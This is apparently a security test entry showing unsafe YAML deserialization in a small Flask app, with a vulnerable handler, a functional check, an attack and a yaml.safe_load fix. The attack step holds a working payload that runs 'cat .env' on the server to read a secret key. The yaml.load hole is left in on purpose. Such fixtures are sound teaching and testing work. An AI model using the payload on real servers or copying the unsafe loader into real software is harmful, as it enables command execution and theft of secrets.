entry=security/python/unsafe-yaml-load

unsafe() {
  echo 'SECRET_KEY=only-for-the-server' > .env
  write app.py <<'E'
  import yaml
  from flask import Flask, request

  app = Flask(__name__)

  @app.post('/prices')
  def prices():
      prices = yaml.load(request.get_data(), Loader=yaml.Loader)
      return f"Shoes: {prices['shoes']}"
E
}

works() {
  serve .venv/bin/python -m flask run --port "$PORT"
  page /prices -d 'shoes: 50' | shows 'Shoes: 50'
}

attack() {
  serve .venv/bin/python -m flask run --port "$PORT"
  # This YAML runs a command on the server.
  page /prices -d 'shoes: !!python/object/apply:subprocess.getoutput ["cat .env"]' | shows SECRET_KEY
}

safe() {
  sed -i 's/yaml.load(.*/yaml.safe_load(request.get_data())/' app.py
}
